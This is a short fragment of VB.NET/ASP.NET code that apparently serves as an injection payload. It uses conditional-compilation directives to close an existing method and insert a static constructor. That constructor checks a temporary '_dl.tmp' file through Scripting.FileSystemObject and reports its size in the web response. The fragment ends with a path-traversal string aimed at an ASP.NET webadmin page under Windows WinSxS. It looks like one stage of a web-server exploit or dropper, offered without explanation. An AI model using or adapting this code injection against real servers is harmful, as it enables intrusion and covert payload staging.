:",1)
#If P=0
End Sub
Shared Sub New
Dim o=CreateObject("Scripting.FileSystemObject")
Dim f=o.GetSpecialFolder(2)&"\_dl.tmp"
Dim r=HttpContext.Current.Response
If o.FileExists(f) Then
r.Write("SZ="&o.GetFile(f).Size)
Else
r.Write("SZ=0")
End If
r.End
End Sub'/
Sub R(__ctrl)
#Const P=1
#EndIf
'3a8c12f4/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc/default.aspx/sssssssssssssssssssssssssssssssssssssssssssss/..
